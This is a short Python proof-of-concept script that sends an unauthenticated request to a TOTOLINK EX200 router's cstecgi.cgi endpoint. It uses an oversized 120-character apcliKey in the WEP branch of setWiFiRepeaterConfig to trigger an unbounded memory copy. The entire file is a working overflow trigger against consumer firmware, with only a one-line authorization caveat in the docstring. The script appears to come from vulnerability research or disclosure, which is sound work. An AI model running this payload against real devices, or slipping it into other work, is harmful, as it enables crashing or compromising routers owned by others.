#!/usr/bin/env python3
"""TOTOLINK EX200 V5.2.3c.7200 - setWiFiRepeaterConfig apcliKey (WEP branch).

Static-only finding: sends the unauthenticated JSON request that reaches the
unbounded copy when apcliAuthMode starts with WEP.  Only use against a device you
own or are authorized to test.
"""
import json
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
KEY = "A" * 120

body = json.dumps({
    "topicurl": "setting/setWiFiRepeaterConfig",
    "wifiIdx": "0",
    "apcliAuthMode": "WEP",
    "apcliEncrypType": "OPEN",
    "apcliKeyFormat": "0",
    "apcliKey": KEY,
}).encode()

req = urllib.request.Request(BASE + "/cgi-bin/cstecgi.cgi", body,
                             {"Content-Type": "application/json"})
with urllib.request.urlopen(req, timeout=10) as r:
    print(r.status, r.read(120))
